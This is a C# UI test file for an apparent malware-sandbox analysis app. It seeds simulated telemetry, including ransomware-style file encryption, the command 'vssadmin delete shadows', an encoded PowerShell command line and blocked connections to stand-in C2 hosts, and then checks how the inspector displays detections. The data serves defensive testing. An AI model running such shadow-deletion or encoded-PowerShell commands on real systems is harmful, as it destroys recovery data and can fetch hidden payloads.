                    Assert.False(File.Exists(Path.Combine(iconCacheDir, $"{pPdf.Id}.png")));
                    Assert.False(File.Exists(Path.Combine(iconCacheDir, $"{pPdf.Id}.meta")));
                }

                // 9. Verify M5: removing the active Level 2 sandbox closes open filter dialogs and returns to Level 1.
                viewModel.Inspector.OpenSandboxDetailCommand.Execute(pdfOpt);
                await viewModel.Inspector.RefreshTelemetryAsync();
                viewModel.Inspector.SelectTabProcessTreeCommand.Execute(null);
                viewModel.Inspector.OpenGlobalFilterDialogCommand.Execute(null);
                PumpUi(window);
                Assert.True(viewModel.Inspector.IsFilterDialogOpen);

                SandvisorStateDocument stateWithoutPdf = state with
                {
                    Sandboxes = state.Sandboxes.Where(s => s.Id != pPdf.Id).ToList(),
                };
                viewModel.Inspector.UpdateSandboxes(
                    stateWithoutPdf,
                    [MakeRunning(pApp), MakeRunning(pFolder), MakeRunning(pWarn, GuestAgentHealth.Unresponsive)]);
                PumpUi(window);
                Assert.True(viewModel.Inspector.IsOverviewMode);
                Assert.False(viewModel.Inspector.IsFilterDialogOpen);
            }
            finally
            {
                window.Close();
            }
        }
        finally
        {
            if (Directory.Exists(tempRoot))
            {
                try
                {
                    Directory.Delete(tempRoot, recursive: true);
                }
                catch (IOException)
                {
                }
                catch (UnauthorizedAccessException)
                {
                }
            }
        }
    }

    [AvaloniaFact]
    public async Task InspectorSixTabWorkspaceAnalysisNeutralStatesRadarsTimelineReportEventsAndForensicHoldEndToEnd()
    {
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
        global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);

        DateTimeOffset t0 = new(2026, 12, 24, 10, 0, 0, TimeSpan.Zero);
        SandvisorStateDocument baseSeed = CreateSeedState(SandvisorLocalizer.EnglishLanguageCode);

        // Configure 3 sandboxes covering all 3 Analysis neutral states + active scored state:
        // - ReviewSandboxId (running, monitored): starts waiting-for-data -> transitions to active scored + ForensicHold!
        // - TriageSandboxId (stopped, unmonitored): AnalysisUnmonitoredState.
        // - DevSandboxId (stopped, monitored, legacy raw rows with 0 slices): AnalysisLegacyUnscoredState.
        List<SandboxProfile> profiles = [.. baseSeed.Sandboxes];
        profiles[1] = profiles[1] with { EnableBehaviorMonitoring = false };
        profiles[2] = profiles[2] with { EnableBehaviorMonitoring = true };
        SandvisorStateDocument seed = baseSeed with { Sandboxes = profiles };

        var backend = new RecordingBackendClient(seed, [CreateSeedRunning()[0]]);

        // Waiting-for-data empty running snapshot initially on ReviewSandboxId.
        backend.SetTelemetry(
            ReviewSandboxId,
            new SandboxTelemetrySnapshot(
                SandboxId: ReviewSandboxId,
                SandboxName: "7-Zip Review Lab",
                IsRunning: true,
                CanOfflineScan: true,
                HasOfflineScan: false,
                LastOfflineScanUtc: null,
                Processes: [],
                Files: [],
                Registry: [],
                Network: [],
                LastSequence: 0,
                IsMonitoringEnabled: true));

        // Legacy v5 unscored stopped sandbox on DevSandboxId (raw rows present, no slices).
        backend.SetTelemetry(
            DevSandboxId,
            CreateStoppedTelemetrySnapshot(DevSandboxId, "Dev Workspace") with
            {
                Processes =
                [
                    new TelemetryProcessRecord(
                        ProcessId: 1200,
                        ParentProcessId: 400,
                        ImageName: "legacy_tool.exe",
                        ImagePath: @"C:\Tools\legacy_tool.exe",
                        CommandLine: "legacy_tool.exe --run",
                        StartedAtUtc: t0.AddMinutes(-10),
                        ExitedAtUtc: t0.AddMinutes(-9),
                        ExitCode: 0,
                        IsAlive: false,
                        IsTrackedRoot: true,
                        Source: TelemetrySource.LiveKernel,
                        ProcessStartKey: 12001ul),
                ],
                Files =
                [
                    new TelemetryFileEvent(
                        Sequence: 1,
                        TimestampUtc: t0.AddMinutes(-10),
                        Action: "Created",
                        Path: @"C:\Users\admin\Desktop\legacy_output.txt",
                        ProcessName: "legacy_tool.exe",
                        ProcessId: 1200,
                        SizeBytes: 128,
                        Sha256: null,
                        CanExtract: false,
                        Source: TelemetrySource.LiveKernel,
                        ProcessStartKey: 12001ul),
                ],
                LastSequence = 1,
                IsMonitoringEnabled = true,
            });

        using var rail = new RecordingRailSessionController();
        using var viewModel = new MainViewModel(backend, rail);
        viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
        var window = new MainWindow(viewModel, ownsViewModel: false, enableBackgroundPolling: false);
        window.Show();
        try
        {
            await viewModel.RefreshStateAsync();
            viewModel.NavigateInspectorCommand.Execute(null);
            viewModel.Inspector.SelectSandboxById(ReviewSandboxId);
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);

            InspectorView inspectorView = FindSingleDescendant<InspectorView>(window);

            // 1. Default landing tab is Behavior Detections; switching to Live Analysis verifies Neutral State 2:
            //    Monitored with 0 events -> Waiting for data (NEVER false-safe Green 100).
            Assert.Equal(InspectorTab.Signals, viewModel.Inspector.SelectedTab);
            viewModel.Inspector.SelectTabAnalysisCommand.Execute(null);
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);
            InspectorAnalysisView analysisView = FindSingleDescendant<InspectorAnalysisView>(inspectorView);
            Assert.Equal(InspectorTab.Analysis, viewModel.Inspector.SelectedTab);
            Assert.True(viewModel.Inspector.ShowAnalysisWaitingData);
            Assert.False(viewModel.Inspector.ShowAnalysisActive);
            Assert.Null(viewModel.Inspector.AnalysisCurrentScore);
            Assert.True(analysisView.FindControl<StackPanel>("AnalysisWaitingDataState")!.IsVisible);

            // 2. Analysis Neutral State 1: Unmonitored sandbox.
            viewModel.Inspector.SelectSandboxById(TriageSandboxId);
            viewModel.Inspector.SelectTabAnalysisCommand.Execute(null);
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);
            Assert.True(viewModel.Inspector.ShowAnalysisUnmonitored);
            Assert.True(analysisView.FindControl<StackPanel>("AnalysisUnmonitoredState")!.IsVisible);

            // 3. Analysis Neutral State 3: Legacy v5 unscored stopped sandbox.
            viewModel.Inspector.SelectSandboxById(DevSandboxId);
            viewModel.Inspector.SelectTabAnalysisCommand.Execute(null);
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);
            Assert.True(viewModel.Inspector.ShowAnalysisLegacyUnscored);
            Assert.True(analysisView.FindControl<StackPanel>("AnalysisLegacyUnscoredState")!.IsVisible);

            // 4. Populate active scored telemetry (including 505 Files + Signals + Forensic Hold) on ReviewSandboxId!
            List<TelemetryFileEvent> bigFiles = new(505);
            for (int i = 1; i <= 505; i++)
            {
                bigFiles.Add(new TelemetryFileEvent(
                    Sequence: i,
                    TimestampUtc: t0.AddSeconds(i * 0.05),
                    Action: i == 1 ? "Created" : "Modified",
                    Path: $@"C:\Users\admin\Documents\doc_{i:000}.locked",
                    ProcessName: "locker.exe",
                    ProcessId: 4001,
                    SizeBytes: 4096,
                    Sha256: null,
                    CanExtract: i <= 3,
                    Source: TelemetrySource.LiveKernel,
                    ProcessStartKey: 9001ul));
            }

            List<TelemetrySecuritySignal> signals =
            [
                new(601, t0.AddSeconds(26), "DirectSyscallDetected", "SyscallMonitor", TelemetrySignalSeverity.Critical, TelemetryTrustLevel.GuestReported, 98, "Direct syscall observed", null, "locker.exe", 4001, 9001ul, TelemetrySource.UserApiHook),
                new(602, t0.AddSeconds(27), "EtwEventWritePatched", "Integrity", TelemetrySignalSeverity.Critical, TelemetryTrustLevel.HostVerified, 95, "Host-verified ETW patch", null, "locker.exe", 4001, 9001ul, TelemetrySource.HostAudit),
            ];

            List<TelemetryApiEvent> apis =
            [
                new(603, t0.AddSeconds(28), 0x0501u, "Crypto", "BCryptEncrypt", "bcrypt.dll", "len=4096", "0x00000000", "locker.exe", 4001, 4004, 9001ul, 1u, "locker.exe+0x1200", 0u, null, TelemetrySource.UserApiHook),
            ];

            backend.SetTelemetry(
                ReviewSandboxId,
                new SandboxTelemetrySnapshot(
                    SandboxId: ReviewSandboxId,
                    SandboxName: "7-Zip Review Lab",
                    IsRunning: true,
                    CanOfflineScan: true,
                    HasOfflineScan: false,
                    LastOfflineScanUtc: null,
                    Processes:
                    [
                        new(4001, 1000, "locker.exe", @"C:\Samples\locker.exe", "locker.exe --encrypt", t0, IsAlive: true, IsTrackedRoot: true, ProcessStartKey: 9001ul),
                    ],
                    Files: bigFiles,
                    Registry:
                    [
                        new(604, t0.AddSeconds(29), "SetValue", @"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "Locker", @"C:\Samples\locker.exe", "locker.exe", 4001, IsPersistence: true),
                    ],
                    Network:
                    [
                        new(605, t0.AddSeconds(30), "TCP", "198.51.100.77", "c2.invalid", 443, "locker.exe", 4001, IsBlocked: true, BytesSent: 256),
                    ],
                    LastSequence: 605,
                    IsMonitoringEnabled: true,
                    ApiEvents: apis,
                    SecuritySignals: signals));

            List<DetectionFindingDto> findings =
            [
                new("f-spec-1", 1, AstaRuleLayer.Specific, "Specific.Ransomware.VssDeleteThenMassWrite", "g-ransom", "t-1", TelemetrySignalSeverity.Critical, TelemetryTrustLevel.GuestReported, "Shadow copy deletion followed by mass encryption", "vssadmin delete shadows", ["T1490", "T1486"], 1, t0.AddSeconds(5), t0.AddSeconds(25), "locker.exe", 4001, IsStrong: true),
                new("f-hook-1", 1, AstaRuleLayer.ApiHook, "Hooks.Crypto.MassEncrypt", "g-hook", "t-1", TelemetrySignalSeverity.High, TelemetryTrustLevel.GuestReported, "Rapid BCryptEncrypt calls", "len=4096", ["T1486"], 4, t0.AddSeconds(10), t0.AddSeconds(28), "locker.exe", 4001),
                new("f-gen-1", 1, AstaRuleLayer.Generic, "System.Persistence.RunKey", "g-run", "t-1", TelemetrySignalSeverity.Medium, TelemetryTrustLevel.GuestReported, "Run key persistence", "HKCU Run", ["T1547.001"], 1, t0.AddSeconds(29), t0.AddSeconds(29), "locker.exe", 4001),
                new("f-cust-1", 1, AstaRuleLayer.Custom, "Custom.Lab.LockerExt", "g-custom", "t-1", TelemetrySignalSeverity.High, TelemetryTrustLevel.GuestReported, "Custom .locked extension rule", ".locked", ["T1486"], 1, t0.AddSeconds(20), t0.AddSeconds(25), "locker.exe", 4001),
            ];

            backend.SetDetectionAnalysis(
                ReviewSandboxId,
                new DetectionAnalysisResponse(
                    SandboxId: ReviewSandboxId,
                    BootSeq: 1,
                    AnalysisRevision: 1,
                    HasData: true,
                    IsLegacyUnscored: false,
                    CurrentSafetyScore: 18,
                    LowestSafetyScore: 18,
                    LowestSafetyScoreElapsedSec: 25.0,
                    Verdict: DetectionVerdict.Malicious,
                    HardCeiling: 30,
                    HasCoverageGap: false,
                    CoverageGapReason: null,
                    ActiveElapsedSec: 30.0,
                    BenignRadarAxes: DetectionRadarAxes.BenignKeys.Select(static k => new DetectionRadarAxisDto(k, 5)).ToList(),
                    MaliciousRadarAxes: DetectionRadarAxes.MaliciousKeys.Select(k => new DetectionRadarAxisDto(k, k == DetectionRadarAxes.Ransomware ? 96 : 12, k == DetectionRadarAxes.Ransomware)).ToList(),
                    AttckHits:
                    [
                        new("T1490", "Impact", TelemetrySignalSeverity.Critical, 1, ["f-spec-1"]),
                        new("T1486", "Impact", TelemetrySignalSeverity.Critical, 3, ["f-spec-1", "f-hook-1", "f-cust-1"]),
                    ],
                    Slices:
                    [
                        new(0, t0, t0.AddSeconds(10), 10.0, 72, -28, false, null, "Asta", [new("System.Persistence.RunKey", AstaRuleLayer.Generic, TelemetrySignalSeverity.Medium, 12.0, "Run key persistence")]),
                        new(1, t0.AddSeconds(10), t0.AddSeconds(30), 30.0, 18, -54, false, null, "Asta+Julius", [new("Specific.Ransomware.VssDeleteThenMassWrite", AstaRuleLayer.Specific, TelemetrySignalSeverity.Critical, 60.0, "Shadow copy deletion")]),
                    ],
                    Findings: findings,
                    ActiveDecisionModelName: "Built-in Offline Baseline",
                    IsUsingOfflineBaseline: true));

            backend.SetForensicHold(ReviewSandboxId, "Irreversible high-risk ransomware activity detected.");

            viewModel.Inspector.SelectSandboxById(ReviewSandboxId);
            viewModel.Inspector.SelectTabAnalysisCommand.Execute(null);
            await viewModel.Inspector.RefreshTelemetryActionCommand.ExecuteAsync(null);
            PumpUi(window);

            // ForensicHoldBanner renders cleanly when Forensic Hold is active.
            Border forensicBanner = Assert.IsType<Border>(inspectorView.FindControl<Border>("ForensicHoldBanner"));
            Assert.True(viewModel.Inspector.ShowForensicHoldBanner);
            Assert.True(forensicBanner.IsVisible);

            // Active Analysis tab: Score 18, dual 6-axis radars, 2 slices, drivers, ATT&CK hits.
            Assert.True(viewModel.Inspector.ShowAnalysisActive);
            Assert.True(analysisView.FindControl<Grid>("AnalysisActiveWorkspace")!.IsVisible);
            Assert.Equal(18, viewModel.Inspector.AnalysisCurrentScore);
            Assert.Equal(6, viewModel.Inspector.BenignRadarAxes.Count);
            Assert.Equal(6, viewModel.Inspector.MaliciousRadarAxes.Count);
            Assert.Equal(2, viewModel.Inspector.AnalysisScorePoints.Count);
            Assert.Equal(2, viewModel.Inspector.AnalysisAttckHits.Count);
            Assert.NotEmpty(viewModel.Inspector.SelectedPointDrivers);

            // 5. Graph tab: GraphRenderCache rebuilds cleanly across Light -> Dark -> Light, 0 idle timer, active drag timer.
            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            PumpUi(window);
            BehaviorGraphCanvas graphCanvas = FindSingleDescendant<BehaviorGraphCanvas>(inspectorView);
            Assert.False(graphCanvas.IsAnimationTimerRunning);
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
            PumpUi(window);
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            PumpUi(window);
            Assert.False(graphCanvas.IsAnimationTimerRunning);

            // 6. Artifacts tab renders cleanly with export button.
            viewModel.Inspector.SelectTabArtifactsCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            InspectorArtifactsView artifactsView = FindSingleDescendant<InspectorArtifactsView>(inspectorView);
            Assert.True(artifactsView.IsVisible);
            Assert.NotEmpty(viewModel.Inspector.PagedArtifacts);

            // 8. Report tab: 3 lifecycle states (waiting persistent -> waiting interim -> ready + R2 rule-layer filter!).
            // 8a. Waiting persistent (CanGenerateInterim == false).
            backend.SetDetectionReport(
                ReviewSandboxId,
                new DetectionReportResponse(ReviewSandboxId, 1, HasReport: false, CanGenerateInterim: false, CooldownRemainingSeconds: 0, IsGenerationInProgress: false, LatestReport: null));
            viewModel.Inspector.SelectTabReportCommand.Execute(null);
            PumpUi(window);
            InspectorReportView reportView = FindSingleDescendant<InspectorReportView>(inspectorView);
            Assert.True(viewModel.Inspector.ShowReportWaitingPersistent);
            Assert.True(reportView.FindControl<StackPanel>("ReportWaitingPersistentState")!.IsVisible);

            // 8b. Waiting interim (running + CanGenerateInterim == true).
            backend.SetDetectionReport(
                ReviewSandboxId,
                new DetectionReportResponse(ReviewSandboxId, 2, HasReport: false, CanGenerateInterim: true, CooldownRemainingSeconds: 0, IsGenerationInProgress: false, LatestReport: null));
            await viewModel.Inspector.RefreshTelemetryActionCommand.ExecuteAsync(null);
            PumpUi(window);
            Assert.True(viewModel.Inspector.ShowReportWaitingInterim);
            Assert.True(reportView.FindControl<StackPanel>("ReportWaitingInterimState")!.IsVisible);

            // 8c. Generate report -> Ready state + R2 rule-layer filter (All=4, Specific=1, ApiHook=1, Generic=1, Custom=1).
            await viewModel.Inspector.GenerateReportCommand.ExecuteAsync(null);
            PumpUi(window);
            Assert.True(viewModel.Inspector.ShowReportReady);
            Assert.True(reportView.FindControl<ScrollViewer>("ReportReadyScrollViewer")!.IsVisible);
            Assert.Equal(4, viewModel.Inspector.FilteredReportFindings.Count);

            viewModel.Inspector.SetReportRuleFilterCommand.Execute("Specific");
            PumpUi(window);
            Assert.Single(viewModel.Inspector.FilteredReportFindings);
            Assert.Equal(AstaRuleLayer.Specific, viewModel.Inspector.FilteredReportFindings[0].Layer);

            viewModel.Inspector.SetReportRuleFilterCommand.Execute("ApiHook");
            PumpUi(window);
            Assert.Single(viewModel.Inspector.FilteredReportFindings);
            Assert.Equal(AstaRuleLayer.ApiHook, viewModel.Inspector.FilteredReportFindings[0].Layer);

            viewModel.Inspector.SetReportRuleFilterCommand.Execute("Generic");
            PumpUi(window);
            Assert.Single(viewModel.Inspector.FilteredReportFindings);
            Assert.Equal(AstaRuleLayer.Generic, viewModel.Inspector.FilteredReportFindings[0].Layer);

            viewModel.Inspector.SetReportRuleFilterCommand.Execute("Custom");
            PumpUi(window);
            Assert.Single(viewModel.Inspector.FilteredReportFindings);
            Assert.Equal(AstaRuleLayer.Custom, viewModel.Inspector.FilteredReportFindings[0].Layer);

            viewModel.Inspector.SetReportRuleFilterCommand.Execute("All");
            PumpUi(window);
            Assert.Equal(4, viewModel.Inspector.FilteredReportFindings.Count);

            // 9. Promoted telemetry tabs: ProcessTree, Files, Registry, Network, API, Detections + 500-row virtualized ListBox!
            viewModel.Inspector.SelectTabProcessTreeCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            InspectorEventsView eventsView = FindSingleDescendant<InspectorEventsView>(inspectorView);
            Assert.True(eventsView.IsVisible);
            Assert.Equal(InspectorTab.ProcessTree, viewModel.Inspector.SelectedTab);
            Assert.Single(viewModel.Inspector.PagedProcesses);

            viewModel.Inspector.SelectTabFilesCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Equal(500, viewModel.Inspector.PagedFiles.Count);
            Assert.Equal(2, viewModel.Inspector.ActiveTotalPages);
            InspectorEventsFileTableView fileTableView = FindSingleDescendant<InspectorEventsFileTableView>(eventsView);
            ListBox fileList = Assert.IsAssignableFrom<ListBox>(fileTableView.FindControl<ListBox>("FileItemsList"));
            Assert.True(fileList.IsVisible);

            viewModel.Inspector.SelectTabRegistryCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Single(viewModel.Inspector.PagedRegistry);

            viewModel.Inspector.SelectTabNetworkCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Single(viewModel.Inspector.PagedNetwork);

            viewModel.Inspector.SelectTabApiCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Single(viewModel.Inspector.PagedApiEvents);

            viewModel.Inspector.SelectTabSignalsCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Equal(InspectorTab.Signals, viewModel.Inspector.SelectedTab);
            Assert.Equal(4, viewModel.Inspector.DetectionListRows.Count);
            Assert.False(viewModel.Inspector.ShowTablePaginationBar);
            InspectorEventsSignalTableView signalTableView = FindSingleDescendant<InspectorEventsSignalTableView>(eventsView);
            ListBox signalList = Assert.IsAssignableFrom<ListBox>(signalTableView.FindControl<ListBox>("SignalItemsList"));
            Assert.True(signalList.IsVisible);
        }
        finally
        {
            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task StoppedSandboxHistoryRetentionEditModeDetailAndScreenshotsAsync()
    {
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        string? screenshotDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");

        DateTimeOffset now = DateTimeOffset.UtcNow;
        SandvisorStateDocument seed = CreateSeedState(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        List<RunningSandboxInfo> seedRunning = CreateSeedRunning();
        var backend = new RecordingBackendClient(seed, seedRunning);

        // Seed rich telemetry for running and persistent stopped sandboxes.
        backend.SetTelemetry(ReviewSandboxId, CreateRichTelemetrySnapshot(ReviewSandboxId, "7-Zip Review Lab", isRunning: true));
        backend.SetTelemetry(DevSandboxId, CreateStoppedTelemetrySnapshot(DevSandboxId, "Dev Workspace"));

        // Seed 3 archived ephemeral sandboxes (one with host memory capture + guest-disk artifact, two others).
        const string EphMemId = "eph-a91f4401";
        const string EphDropId = "eph-b82e5502";
        const string EphNetId = "eph-c73d6603";

        backend.SetTelemetry(EphMemId, new SandboxTelemetrySnapshot(
            SandboxId: EphMemId,
            SandboxName: "invoice_macro_2026.exe",
            IsRunning: false,
            CanOfflineScan: false,
            HasOfflineScan: false,
            LastOfflineScanUtc: null,
            Processes:
            [
                new TelemetryProcessRecord(4100, 1000, "invoice_macro_2026.exe", @"C:\SandvisorIncoming\invoice_macro_2026.exe", "\"invoice_macro_2026.exe\" /silent", now.AddMinutes(-18), now.AddMinutes(-15), 0, true, false),
                new TelemetryProcessRecord(4240, 4100, "powershell.exe", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -enc SQBFAFgA...", now.AddMinutes(-17), now.AddMinutes(-15), 0, false, false),
            ],
            Files:
            [
                new TelemetryFileEvent(1, now.AddMinutes(-17), "MemoryCapture", @"C:\ProgramData\Sandvisor\telemetry\memcaptures\eph-a91f4401\unpacked_payload.dll", "invoice_macro_2026.exe", 4100, 184320, "e3b0c44298fc1c14", CanExtract: true, Source: TelemetrySource.UserApiHook),
                new TelemetryFileEvent(2, now.AddMinutes(-16), "Created", @"C:\Users\admin\AppData\Local\Temp\stage2.dat", "powershell.exe", 4240, 24576, null, CanExtract: false, Source: TelemetrySource.LiveKernel),
            ],
            Registry:
            [
                new TelemetryRegistryEvent(3, now.AddMinutes(-16), "SetValue", @"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "UpdaterSvc", @"C:\Users\admin\AppData\Local\Temp\stage2.dat", "powershell.exe", 4240, IsPersistence: true),
            ],
            Network:
            [
                new TelemetryNetworkEvent(4, now.AddMinutes(-16), "TCP", "185.220.101.45", "cdn-update.example", 443, "powershell.exe", 4240, IsBlocked: true),
            ],
            LastSequence: 4,
            DatabaseSizeBytes: 1_900_000,
            IsMonitoringEnabled: true,
            IsArchived: true,
            HasDisk: false,
            ArchivedAtUtc: now.AddMinutes(-15)));

        backend.SetTelemetry(EphDropId, new SandboxTelemetrySnapshot(
            SandboxId: EphDropId,
            SandboxName: "Keygen_v3.2_Portable.exe",
            IsRunning: false,
            CanOfflineScan: false,
            HasOfflineScan: false,
            LastOfflineScanUtc: null,
            Processes:
            [
                new TelemetryProcessRecord(5100, 1000, "Keygen_v3.2_Portable.exe", @"C:\SandvisorIncoming\Keygen_v3.2_Portable.exe", null, now.AddHours(-2), now.AddHours(-2).AddMinutes(1), 0, true, false),
            ],
            Files:
            [
                new TelemetryFileEvent(1, now.AddHours(-2), "Created", @"C:\Users\admin\AppData\Roaming\patch.tmp", "Keygen_v3.2_Portable.exe", 5100, 8192, null, CanExtract: false, Source: TelemetrySource.LiveKernel),
            ],
            Registry: [],
            Network: [],
            LastSequence: 1,
            DatabaseSizeBytes: 840_000,
            IsMonitoringEnabled: true,
            IsArchived: true,
            HasDisk: false,
            ArchivedAtUtc: now.AddHours(-2)));

        backend.SetTelemetry(EphNetId, new SandboxTelemetrySnapshot(
            SandboxId: EphNetId,
            SandboxName: "WeChatSetup_3.9.exe",
            IsRunning: false,
            CanOfflineScan: false,
            HasOfflineScan: false,
            LastOfflineScanUtc: null,
            Processes:
            [
                new TelemetryProcessRecord(6100, 1000, "WeChatSetup_3.9.exe", @"C:\SandvisorIncoming\WeChatSetup_3.9.exe", null, now.AddHours(-5), now.AddHours(-5).AddMinutes(2), 0, true, false),
            ],
            Files: [],
            Registry: [],
            Network: [],
            LastSequence: 1,
            DatabaseSizeBytes: 620_000,
            IsMonitoringEnabled: true,
            IsArchived: true,
            HasDisk: false,
            ArchivedAtUtc: now.AddHours(-5)));

        static DetectionAnalysisResponse MakeHistoryScore(string id, int score, DetectionVerdict verdict) =>
            new(
                SandboxId: id,
                BootSeq: 1,
                AnalysisRevision: 1,
                HasData: true,
                IsLegacyUnscored: false,
                CurrentSafetyScore: score,
                LowestSafetyScore: score,
                LowestSafetyScoreElapsedSec: 10.0,
                Verdict: verdict,
                HardCeiling: 100,
                HasCoverageGap: false,
                CoverageGapReason: null,
                ActiveElapsedSec: 20.0,
                BenignRadarAxes: [],
                MaliciousRadarAxes: [],
                AttckHits: [],
                Slices: [],
                Findings: [],
                ActiveDecisionModelName: "Built-in",
                IsUsingOfflineBaseline: true,
                DecisionCallsUsed: 0,
                DecisionCallBudget: 24);

        backend.SetDetectionAnalysis(ReviewSandboxId, MakeHistoryScore(ReviewSandboxId, 18, DetectionVerdict.Malicious));
        backend.SetDetectionAnalysis(TriageSandboxId, MakeHistoryScore(TriageSandboxId, 92, DetectionVerdict.Safe));
        backend.SetDetectionAnalysis(DevSandboxId, MakeHistoryScore(DevSandboxId, 86, DetectionVerdict.Safe));
        backend.SetDetectionAnalysis(EphMemId, MakeHistoryScore(EphMemId, 8, DetectionVerdict.Malicious));
        backend.SetDetectionAnalysis(EphDropId, MakeHistoryScore(EphDropId, 46, DetectionVerdict.Suspicious));
        backend.SetDetectionAnalysis(EphNetId, MakeHistoryScore(EphNetId, 97, DetectionVerdict.Safe));

        using var rail = new RecordingRailSessionController();
        using var viewModel = new MainViewModel(backend, rail);
        viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
        var window = new MainWindow(viewModel, ownsViewModel: false, enableBackgroundPolling: false);
        window.Show();
        try
        {
            await viewModel.RefreshStateAsync();
            viewModel.NavigateInspectorCommand.Execute(null);
            await viewModel.Inspector.RefreshOverviewCoreAsync();
            PumpUi(window);

            // 1. Overview Browse Mode: Unified grid (2 running + 4 stopped), ZERO horizontal divider!
            Assert.True(viewModel.Inspector.IsOverviewMode);
            Assert.Equal(6, viewModel.Inspector.OverviewSandboxes.Count);
            Assert.Equal(2, viewModel.Inspector.RunningOverviewCount);
            Assert.Equal(4, viewModel.Inspector.StoppedOverviewCount);

            InspectorOverviewView overviewView = FindSingleDescendant<InspectorOverviewView>(window);
            Assert.DoesNotContain(
                overviewView.GetVisualDescendants().OfType<Border>(),
                b => Math.Abs(b.Height - 1.0) < 0.01 && b.Bounds.Width > 100);

            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "stopped-history-overview-browse-light.png");

            // 2. Enter Edit Mode -> Running tiles dim, checkboxes appear on stopped tiles, floating bottom bar appears on selection.
            viewModel.Inspector.EnterOverviewEditModeCommand.Execute(null);
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsOverviewEditMode);
            Assert.False(viewModel.Inspector.ShowOverviewEditActionBar);
            ItemsControl overviewItemsControl = Assert.IsType<ItemsControl>(overviewView.FindControl<ItemsControl>("OverviewItemsControl"));
            Assert.Contains("EditMode", overviewItemsControl.Classes);
            List<Button> runningButtons = overviewItemsControl
                .GetVisualDescendants()
                .OfType<Button>()
                .Where(static b => b.Classes.Contains("OverviewSpecimen") && b.Classes.Contains("Running"))
                .ToList();
            Assert.Equal(2, runningButtons.Count);
            Assert.All(runningButtons, static b =>
            {
                Assert.False(b.IsHitTestVisible);
                Assert.False(b.Focusable);
                Assert.False(b.IsTabStop);
            });

            InspectorSandboxOption ephMemOpt = Assert.Single(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == EphMemId);
            InspectorSandboxOption devOpt = Assert.Single(viewModel.Inspector.OverviewSandboxes, s => s.SandboxId == DevSandboxId);

            // Real Avalonia mouse Shift+Click range select through Button + tunnel handler across stopped tiles!
            List<Button> stoppedButtons = overviewItemsControl
                .GetVisualDescendants()
                .OfType<Button>()
                .Where(static b => b.Classes.Contains("OverviewSpecimen") && b.Classes.Contains("Stopped"))
                .ToList();
            Assert.Equal(4, stoppedButtons.Count);
            viewModel.Inspector.ClearOverviewSelectionCommand.Execute(null);
            PumpUi(window);

            Point? firstTilePos = stoppedButtons[0].TranslatePoint(new Point(20, 20), window);
            Point? thirdTilePos = stoppedButtons[2].TranslatePoint(new Point(20, 20), window);
            Assert.NotNull(firstTilePos);
            Assert.NotNull(thirdTilePos);
            window.MouseDown(firstTilePos.Value, MouseButton.Left, RawInputModifiers.None);
            window.MouseUp(firstTilePos.Value, MouseButton.Left, RawInputModifiers.None);
            PumpUi(window);
            Assert.Equal(1, viewModel.Inspector.SelectedEditCount);

            window.MouseDown(thirdTilePos.Value, MouseButton.Left, RawInputModifiers.Shift);
            window.MouseUp(thirdTilePos.Value, MouseButton.Left, RawInputModifiers.Shift);
            PumpUi(window);
            Assert.Equal(3, viewModel.Inspector.SelectedEditCount);

            // Searching with 0 stopped matches in Edit Mode keeps Done button visible, disables Select All,
            // keeps Edit header row above the empty state (when 0 total matches), and preserves selections across 4s poll!
            viewModel.Inspector.OverviewSearchText = "7-Zip Review Lab";
            PumpUi(window);
            Button? editDoneBtn = overviewView.FindControl<Button>("OverviewEditDoneButton");
            Button? selectAllBtn = overviewView.FindControl<Button>("OverviewSelectAllButton");
            Grid? headerRow = overviewView.FindControl<Grid>("OverviewHeaderRow");
            StackPanel? searchEmptyState = overviewView.FindControl<StackPanel>("OverviewSearchEmptyState");
            Assert.NotNull(editDoneBtn);
            Assert.NotNull(selectAllBtn);
            Assert.NotNull(headerRow);
            Assert.NotNull(searchEmptyState);
            Assert.True(editDoneBtn.IsVisible);
            Assert.False(selectAllBtn.IsEnabled);

            viewModel.Inspector.OverviewSearchText = "zzz-no-such-sandbox";
            PumpUi(window);
            Assert.True(viewModel.Inspector.ShowOverviewFilterEmpty);
            Assert.True(searchEmptyState.IsVisible);
            Assert.False(selectAllBtn.IsEnabled);
            Point? headerTop = headerRow.TranslatePoint(new Point(0, 0), overviewView);
            Point? emptyTop = searchEmptyState.TranslatePoint(new Point(0, 0), overviewView);
            Assert.NotNull(headerTop);
            Assert.NotNull(emptyTop);
